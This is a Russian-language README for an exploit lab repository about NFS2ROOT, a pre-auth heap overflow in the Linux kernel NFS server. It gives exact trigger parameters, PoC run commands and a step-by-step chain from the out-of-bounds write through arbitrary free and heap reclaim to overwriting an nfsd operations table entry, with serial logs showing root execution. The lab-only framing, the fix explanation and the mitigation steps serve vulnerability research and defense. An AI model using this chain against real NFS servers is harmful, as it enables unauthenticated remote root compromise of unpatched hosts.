# nfs2root_demo — NFS2ROOT (CVE-2026-99362) lab

**GitHub repo:** `nfs2root_demo` · **CVE:** [CVE-2026-99362](https://cveawg.mitre.org/api/cve/CVE-2026-99362) · **CVSS:** 9.8 · **Scope:** isolated lab / authorized testing only

Демонстрация уязвимости **NFS2ROOT** в сервере NFS ядра Linux (`nfsd`):
pre-auth out-of-bounds write в кэше ответов NFSv4.1/4.2. Всё выполняется
только в локальной лаборатории (QEMU + собранное уязвимое ядро).

В репозитории две стадии:
- `run-demo.sh` — KASAN-ядро и первопричина: OOB-запись 80 байт;
- `lab/run-rce-lab.sh` — **lab-only RCE**: OOB → arbitrary free → UAF-reclaim
  kmalloc-192 → запись в таблицу `nfsd4_ops` → вызов lab-функции →
  `call_usermodehelper("/pwn")` → `id`/`hostname` от root.

> ⚠️ Только для собственных тестовых стендов. PoC отказывается работать
> с публичными адресами; любые внешние хосты не затрагиваются.
> RCE-демо намеренно использует лабораторную инструментацию (`nokaslr`,
> печать адресов сессий/слотов, lab-функцию-payload, `rodata=off`,
> отключённый hardening). Это не готовый remote-эксплойт против реального
> хоста: для него всё ещё нужны KASLR/heap-утечки и реальная цель
> control-flow вместо lab-payload.

---

## 1. Что за уязвимость

| Параметр | Значение |
|---|---|
| CVE | CVE-2026-99362 («NFS2ROOT») |
| Компонент | Linux kernel `nfsd`, `fs/nfsd/nfs4state.c`, `fs/nfsd/nfs4xdr.c` |
| Тип | Heap out-of-bounds write (CWE-787) |
| Вектор | Network, pre-auth, без user interaction; только TCP/2049 |
| CVSS | 9.8 (NVD) / 9.4 (Red Hat) |
| Затронуто | ядра с 3.16; исправлено в 5.10.275, 5.15.226, 6.1.193, 6.6.163, 6.12.117, 6.18.61, 7.3.2, 7.4-rc1 |
| Условия | запущен `nfsd`, включён NFSv4.1/4.2, ядро без фикса |
| Статус эксплойта | публичного нет; OpenSec приватно передали remote-root мейнтейнерам |

Фикс: `nfsd: preflight SEQUENCE replies before accepting a slot`
(upstream `35ff1a7a7e38`, stable `aff12e327620` и др.) — ссылки в конце.

---

## 2. Как это работает

### 2.1 Reply cache сессии NFSv4.1

NFSv4.1 вводит сессии и слоты. Каждый слот хранит копию ответа сервера,
чтобы при ретрансмиссии вернуть тот же ответ (семантика exactly-once).
В `fs/nfsd/nfs4state.c`:

```c
#define NFSD_MIN_HDR_SEQ_SZ  (24 + 12 + 44)   /* == 80 */

static inline u32 slot_bytes(struct nfsd4_channel_attrs *ca)
{
        u32 size;
        if (ca->maxresp_cached < NFSD_MIN_HDR_SEQ_SZ)
                size = 0;
        else
                size = ca->maxresp_cached - NFSD_MIN_HDR_SEQ_SZ;
        return size + sizeof(struct nfsd4_slot);
}
```

- 24 байта — RPC-заголовок ответа (xid, REPLY, accepted, verifier, accept_stat);
- 12 байт — заголовок COMPOUND (status, taglen, opcnt при пустом tag);
- 44 байта — результат SEQUENCE (opnum+status, sessionid, seqid, slotid,
  highest/target slotid, status_flags).

Кэшировать нужно только то, что идёт **после** результата SEQUENCE, поэтому
`sl_data[]` = `maxresp_cached - 80`. Клиент в `CREATE_SESSION` может
запросить `ca_maxresponsesize_cached` сколь угодно малым — минимальной
проверки нет. При `maxresp_cached = 80` каждый слот получает
**sl_data[] нулевой длины**.

### 2.2 Уязвимый путь

При `SEQUENCE` с `cachethis = true` сервер берёт `maxresp_cached` как лимит
ответа и **сужает** буфер XDR *до* того, как принять slot seqid:

```c
buflen = (seq->cachethis) ? session->se_fchannel.maxresp_cached
                          : session->se_fchannel.maxresp_sz;
if (xdr_restrict_buflen(xdr, buflen - rqstp->rq_auth_slack))
        goto out_put_session;
...
slot->sl_seqid = seq->seqid;
slot->sl_flags |= NFSD4_SLOT_INUSE;
```

Атакующий подбирает длину tag COMPOUND так, чтобы буфер уже был заполнен
ровно до лимита. При `maxresp_cached = 80` и tag = **44** байта:

```
24 (RPC header) + 4 (compound status) + 4 (taglen) + 44 (tag) + 4 (opcnt) = 80
```

Далее:

1. `nfsd4_encode_operation()` пытается зарезервировать 8 байт под
   `opnum + status` — `xdr_reserve_space()` возвращает NULL, потому что
   буфер уже ровно 80/80.
2. Код уходит на `release:`, **не вызывая** `nfsd4_encode_sequence()`.
   Поэтому `cstate.data_offset` остаётся нулевым (он выставляется только
   в `nfsd4_encode_sequence()`), а `op->status` не перезаписывается и
   остаётся `nfs_ok`.
3. `nfs4svc_encode_compoundres()` дописывает status/tag/opcnt (место было
   зарезервировано заранее) и вызывает `nfsd4_sequence_done()`.
4. Тот видит успешный статус и вызывает `nfsd4_store_cache_entry()`:

```c
base = resp->cstate.data_offset;          /* == 0, а не после SEQUENCE */
slot->sl_datalen = buf->len - base;       /* == 80 */
read_bytes_from_xdr_buf(buf, base, slot->sl_data, slot->sl_datalen);
                                          /* sl_data[] длиной 0 -> OOB write */
```

В буфер нулевой длины копируется весь 80-байтовый ответ, включая
RPC/COMPOUND-заголовки и **44 байта tag, полностью контролируемые
атакующим**. KASAN показывает ровно `Write of size 80`:

```
BUG: KASAN: slab-out-of-bounds in read_bytes_from_xdr_buf+0x1bc/0x390
Write of size 80 at addr ffff888003a549cd by task kunit_try_catch/24
 __asan_memcpy
 read_bytes_from_xdr_buf
 nfsd4_sequence_done
 nfs4svc_encode_compoundres
```

Никакой экспорт, filehandle или аутентификация для этого не нужны:
`EXCHANGE_ID` → `CREATE_SESSION` → `SEQUENCE` выполняются до проверки
экспортов. Отсюда pre-auth и remote.

### 2.3 Почему помогает фикс

Фикс заранее проверяет, помещается ли результат SEQUENCE (+ slack под
ошибку следующей операции) в согласованный лимит, и только потом сужает
буфер и «съедает» slot seqid:

```c
maxlen = buflen - rqstp->rq_auth_slack;
respsize = nfsd4_max_reply(rqstp, &args->ops[0]);
if (!nfsd4_last_compound_op(rqstp))
        respsize += COMPOUND_ERR_SLACK_SPACE;
if (xdr->buf->len + respsize > maxlen)
        goto out_put_session;
if (xdr_restrict_buflen(xdr, maxlen))
        goto out_put_session;
```

С нашим tag 44: `len = 80`, `maxlen = 80`, `respsize = 44` → проверка
не проходит, SEQUENCE возвращает ошибку, слот и reply cache не трогаются
(как и требует RFC 8881 §2.10.6.1.2).

---

## 3. Что в репозитории

```
nfs2root_demo/
├── poc/nfs2root_poc.py              # EXCHANGE_ID -> CREATE_SESSION -> SEQUENCE (tag 44)
├── poc/nfs2root_exploit.py          # exploit stage 1: OOB heap read / free primitives
├── poc/nfs2root_rce.py              # lab RCE chain (OP_CREATE symlink -> ops[65] -> /pwn)
├── lab/build-kernel.sh              # Linux 6.6.60 + KASAN (inside Docker)
├── lab/build-kernel-docker.sh
├── lab/build-exploit-kernel.sh      # no-KASAN exploit kernel (DWARF, relaxed SLUB)
├── lab/build-instrumented-kernel.sh # kernel with address prints + lab payload
├── lab/build-instrumented-kernel-docker.sh
├── lab/make-initramfs.sh            # minimal Alpine initramfs, nfsd + /pwn
├── lab/run-qemu.sh                  # manual QEMU
├── lab/run-exploit-lab.sh           # QEMU + stage-1 harness
├── lab/run-rce-lab.sh               # QEMU + lab RCE harness
├── run-demo.sh                      # KASAN trigger demo
├── SECURITY.md                      # lab-only / authorized-use policy
├── .gitignore                       # build artifacts, logs, __pycache__
└── README.md
```

Базовый PoC не содержит шеллкода и не пытается получить root — он доводит
ядро до OOB-записи, видимой в KASAN-консоли. RCE-цепочка вынесена отдельно
в `poc/nfs2root_rce.py` и `lab/run-rce-lab.sh`; она работает только с
лабораторным инструментированным ядром и печатает доказательство на serial.

---

## 4. Запуск демо

Требования: macOS/Linux с QEMU (`qemu-system-aarch64`) и Docker (для
сборки ядра). На Apple Silicon всё собирается нативно под arm64.

```bash
cd nfs2root_demo

# 1. Уязвимое ядро 6.6.60 с KASAN (10–25 минут, ~10 ГБ в Docker)
bash lab/build-kernel-docker.sh

# 2. Минимальный initramfs (несколько секунд)
bash lab/make-initramfs.sh

# 3. Запуск: QEMU + PoC + KASAN-лог
bash run-demo.sh
```

Ожидаемый результат в конце:

```
[+] EXCHANGE_ID ok: clientid=0x... seqid=1
[+] CREATE_SESSION ok: sessionid=...
    server fore attrs: ... maxresp_cached=80 ...
[*] sending crafted SEQUENCE (tag=44B, cachethis=1)
...
================= SERIAL LOG (KASAN) =================
BUG: KASAN: slab-out-of-bounds in read_bytes_from_xdr_buf
Write of size 80 ...
 nfsd4_sequence_done
 nfs4svc_encode_compoundres
```

Ручной запуск QEMU без скрипта:

```bash
qemu-system-aarch64 -M virt -cpu max -m 2048 -smp 2 \
  -kernel lab/out/Image -initrd lab/out/initramfs.cpio.gz \
  -append "console=ttyAMA0 rdinit=/init" \
  -netdev user,id=n0,hostfwd=tcp:127.0.0.1:12049-:2049 \
  -device virtio-net-device,netdev=n0 \
  -display none -serial file:lab/out/qemu-serial.log

python3 poc/nfs2root_poc.py 127.0.0.1 12049
```

Проверка самого PoC без ядра: `python3 poc/nfs2root_poc.py --help`.
Публичные IP блокируются; для лабораторной VM в приватной сети нужен
флаг `--allow-private`. Режим `--no-trigger` выполняет только
`EXCHANGE_ID` + `CREATE_SESSION` и не отправляет опасный COMPOUND —
удобно, чтобы проверить стенд перед триггером.

### Результат проверки (2026-11-27)

Стенд: Apple M1 Pro, QEMU 11.1.3 (TCG, arm64), ядро `6.6.60 #1`
с `KASAN_OUTLINE`, nfsd с `+4.1 +4.2`. PoC отработал с первого запуска:

```
[*] negotiating ca_maxresponsesize_cached = 80
[*] crafted COMPOUND tag length          = 44
[+] EXCHANGE_ID ok: clientid=0x1b68096bfb8886a0 seqid=1
[+] CREATE_SESSION ok: sessionid=1b68096bfb8886a00100000000000000
    server fore attrs: maxreq_sz=4096 maxresp_sz=4096 maxresp_cached=80 ...
[*] sending crafted SEQUENCE (tag=44B, cachethis=1)
[!] incomplete reply: short XDR: need 4 at 56, have 0
    expected: the vulnerable encode path stopped before writing the SEQUENCE result
```

Серверная сторона (serial console):

```
BUG: KASAN: slab-out-of-bounds in read_bytes_from_xdr_buf+0x128/0x170
Write of size 80 at addr ffff0000123503c7 by task nfsd/104
Call trace:
 memcpy
 read_bytes_from_xdr_buf
 nfsd4_sequence_done
 nfs4svc_encode_compoundres
 nfsd_dispatch
 svc_process
...
Allocated by task 104:
 __kmalloc
 nfsd4_create_session
...
The buggy address belongs to the object at ffff000012350380
 which belongs to the cache kmalloc-96 of size 96
The buggy address is located 71 bytes inside of
 allocated 72-byte region [ffff000012350380, ffff0000123503c8)
```

72-байтовый регион — это `struct nfsd4_slot` с «нулевым» `sl_data[]`
(flexible array начинается с offset 71); копирование 80 байт reply
начинается на последнем байте объекта и уходит за границу на 79 байт.
Это ровно та первопричина, которую закрывает фикс.

### Exploit-стенд (lab RCE research)

Для перехода от триггера к RCE собран отдельный лабораторный стенд:

- `lab/build-exploit-kernel.sh` — Linux 6.6.60 без KASAN, `nokaslr`,
  SLUB freelist randomization/hardening off, init_on_alloc/free off, DWARF;
- `lab/run-exploit-lab.sh` — QEMU + System.map + запуск harness;
- `poc/nfs2root_exploit.py` — стадия 1: OOB heap read.

Результаты стадии 1 (2026-11-27):

- Перезапись соседнего слота работает: `maxresp_cached=136`, tag=100 (tag
  должен быть кратен 4; иначе XDR-паддинг делает reply длиннее лимита и
  `xdr_restrict_buflen()` срабатывает раньше уязвимого пути), слот 128 байт →
  kmalloc-128.
- Replay-путь отдаёт `sl_datalen` байт из кучи. Одиночный
  `xdr_reserve_space()` не может превысить PAGE_SIZE, поэтому leak = 4000
  байт (4080 с заголовками ≤ 4096).
- Масштабированный прогон: 300/300 сессий отдали по 4000 байт; дампы
  `lab/out/leak300.bin.*`.
- В дампах найдены валидные heap-указатели и freelist-цепочки kmalloc-128
  (шаг 0x80), а также подтверждён `free_svc_cred → put_group_info →
  groups_free/kvfree` (в serial — vfree-предупреждения для `init_groups`).
  Это уже примитивы arbitrary free / refcount.
- Сессионных объектов (`kmalloc-192`) в срезах пока нет: нужен page-level
  heap grooming, чтобы за страницей слотов оказалась страница сессий.

Важно: `sl_status` слота — `__be32`; чтобы `sequence_done()` пропустил
`store_cache_entry()`, значение `nfserr_replay_cache` (11002) надо писать
big-endian. В первых прогонах это было не так, из-за чего `groups_free`
вызывался на `init_groups` (vfree warnings); в harness это исправлено.

### RCE-стадия (lab): достигнут root

Стенд: `lab/build-instrumented-kernel.sh` (Linux 6.6.60, no KASAN, `nokaslr`,
SLUB freelist randomization/hardening off, `init_on_*` off, `DEBUG_INFO_NONE`;
`STRICT_KERNEL_RWX=y` — arm64 его форсирует, поэтому QEMU запускается с
`rodata=off`), `lab/make-initramfs.sh` (1 nfsd-поток, `/pwn`), QEMU `-smp 1`
(одна vCPU — чтобы `kfree(S_T)` и следующий kmalloc-192 шли на одном CPU) и
`lab/run-rce-lab.sh`.

Запуск:

```bash
# первый раз ~20–30 минут; /build — persistent Docker volume,
# последующие сборки пересобирают только изменённые файлы nfsd
bash lab/build-instrumented-kernel-docker.sh

# initramfs с /pwn и одним nfsd-потоком
bash lab/make-initramfs.sh

# QEMU + harness; proof печатается из serial
bash lab/run-rce-lab.sh
```

Цепочка (`poc/nfs2root_rce.py`):

1. `EXCHANGE_ID` → `CREATE_SESSION` A и T. Ядро печатает их адреса
   (`NFS2ROOT-LAB session=...`).
2. OOB A0→A1: tag=100, `maxresp_cached=136`; payload задаёт в соседнем
   слоте `sl_cred.cr_principal = S_T`. Обычный `SEQUENCE` на A1
   (`cachethis=0`) вызывает `store_cache_entry → free_svc_cred → kfree(S_T)`.
3. Reclaim: запрос с `OP_CREATE`/`NF4LNK` и 183-байтовой symlink-data.
   Декодер делает `svcxdr_dupstr(len+1=184)` → `kmalloc(8+184=192)`;
   первая такая аллокация получает `S_T` (tmpalloc-принт:
   `tb=...S_T len=184 ksize=192`), в object+8 копируется fake-session:
   `se_client`, `se_sessionid`, `se_fchannel` (`maxresp_cached=44`,
   `maxreqs=2`, `maxops=8`, `maxreq_sz=4096`), self-loop `se_conns` и
   `se_slots[0] = X = nfsd4_ops[65].op_release - 103`.
4. `SEQUENCE` fake-сессии с tag=8 (`cachethis=1`): reply-буфер ровно 44,
   `xdr_restrict_buflen(44)`, encode не успевает зарезервировать 8 байт,
   `data_offset=0`; store копирует 44 байта в `X+71`, и tag (адрес
   lab-функции) попадает в `nfsd4_ops[65].op_release`; `op_flags`
   получает BE-opcnt `0x02000000`.
5. Trigger: COMPOUND minor=2, один op `65` (`OP_LAYOUTSTATS`, нулевой
   entry, decoder=`notsupp`). `nfs41_check_op_ordering()` не пропускает
   op как первый, `nfsd4_encode_operation()` уходит в status/release и
   вызывает перезаписанный `op_release` — `nfs2root_lab_release()`.
6. Lab-payload вызывает `call_usermodehelper("/pwn", ...)`; `/pwn`
   печатает `id`, `hostname`, `NFS2ROOT-RCE-OK`.

Ключевая отладка: `OP_CREATE` в NFSv4 — **6**, а не 8. `8` — это
`OP_DELEGRETURN`; с ним decoder читает stateid, возвращает `nfs_ok`,
fh-check даёт `nfserr_nofilehandle`, и symlink-ветка (tmpbuf 192) вообще
не выполняется. После исправления на 6 первая link-аллокация попадает в
`S_T`.

Подтверждение (serial, прогон 2026-11-27):

```
NFS2ROOT-LAB store slot=ffff0000060a8300 len=80 base=80 status=0 flags=1 principal=ffff000006081d80
NFS2ROOT-LAB tmpalloc tb=ffff000006081d80 len=184 ksize=192
NFS2ROOT-LAB store slot=ffff800081f24bb9 len=44 base=0 status=606535680 flags=3 principal=0000000000000000
NFS2ROOT-LAB release u=ffff000006208060 path=/pwn
uid=0(root) gid=0(root)
(none)
NFS2ROOT-RCE-OK
NFS2ROOT-LAB umh ret=0
```

`ffff000006081d80` — `S_T` (session T), `ffff800081f24bb9` — `X` в
`nfsd4_ops` (entry65), `uid=0(root)` — payload выполнен от root, `(none)` —
вывод `hostname` в initramfs.

После доказательства VM может упасть (в serial виден oops в
`nfsd4_process_cb_update`) — это следствие UAF/повреждённого session-состояния
и ожидаемо для lab-стенда; доказательство уже напечатано, runner убивает QEMU.

**Статус:** локальный RCE достигнут. Цепочка не является готовым
remote-эксплойтом: адреса сессий/слотов получены из lab-принтов, KASLR
выключен, `rodata=off` и отключён SLUB-hardening; вместо lab-payload
реальному эксплойту нужны утечки и реальный gadget/ROP. Внешние хосты
не затрагивались.

---

## 5. Ограничения демо

- Без KASAN 80-байтовая запись может «тихо» испортить соседний slab-объект
  или привести к падению — это недетерминированно; именно поэтому триггер
  демонстрируется на KASAN-ядре.
- RCE-демо — лабораторное: адреса сессий/слотов берутся из принтов ядра,
  KASLR выключен, `rodata=off`, SLUB hardening/randomization выключены,
  а конечная цель control-flow — lab-функция, вызывающая
  `call_usermodehelper("/pwn")`. Это не готовый remote-эксплойт.
- После proof VM может упасть (UAF и повреждённые session/conn-структуры);
  доказательство уже напечатано. Реальному эксплойту понадобятся
  KASLR/heap-утечки, стабильный heap grooming и реальная цель вместо
  lab-payload; в публичных источниках эксплойта нет.
- Демонстрация на 6.6.60. Для дистрибутивных ядер проверяйте их CVE-трекер:
  upstream-версия в списке фиксов не всегда совпадает с патч-статусом вендора.

---

## 6. Защита

1. Пропатчить ядро до версии из списка фиксов и перезагрузиться.
2. До патча: ограничить TCP/2049 доверенными клиентами/сетью; при
   неиспользуемом NFS — остановить `nfs-server`.
3. Проверить уязвимость хоста:

```bash
uname -r
cat /proc/fs/nfsd/versions   # +4.1 / +4.2 => уязвимый путь включён
systemctl is-active nfs-server nfs-kernel-server
ss -ltnp | grep ':2049'
```

4. Мониторинг: предупреждения `nfsd4_check_resp_size`, всплески коротких
   NFSv4.1-сессий, oops в `nfsd4_*`/`svc_*`, необычные процессы от
   kernel workers.

---

## 7. Источники

- Kernel fix (patch): [nfsd: preflight SEQUENCE replies before accepting a slot](https://github.com/gregkh/linux/commit/aff12e327620258123f847d7d06565f4555c5cb4.patch)
- CVE record: [cveawg.mitre.org](https://cveawg.mitre.org/api/cve/CVE-2026-99362)
- BleepingComputer: [New NFS2ROOT Linux flaw can let attackers gain root privileges](https://www.bleepingcomputer.com/news/security/new-nfs2root-linux-flaw-can-let-attackers-gain-root-privileges/)
- Mallory: [NFS2ROOT: Linux nfsd SEQUENCE Reply Cache Heap Overflow](https://mallory.ai/vulnerabilities/CVE-2026-99362)
- Red Hat: [CVE-2026-99362](https://access.redhat.com/security/cve/cve-2026-99362)
- Ubuntu: [CVE-2026-99362](https://ubuntu.com/security/CVE-2026-99362)
- GovCERT.HK: [Security Alert](https://www.govcert.gov.hk/en/alerts_detail.php?id=2219)
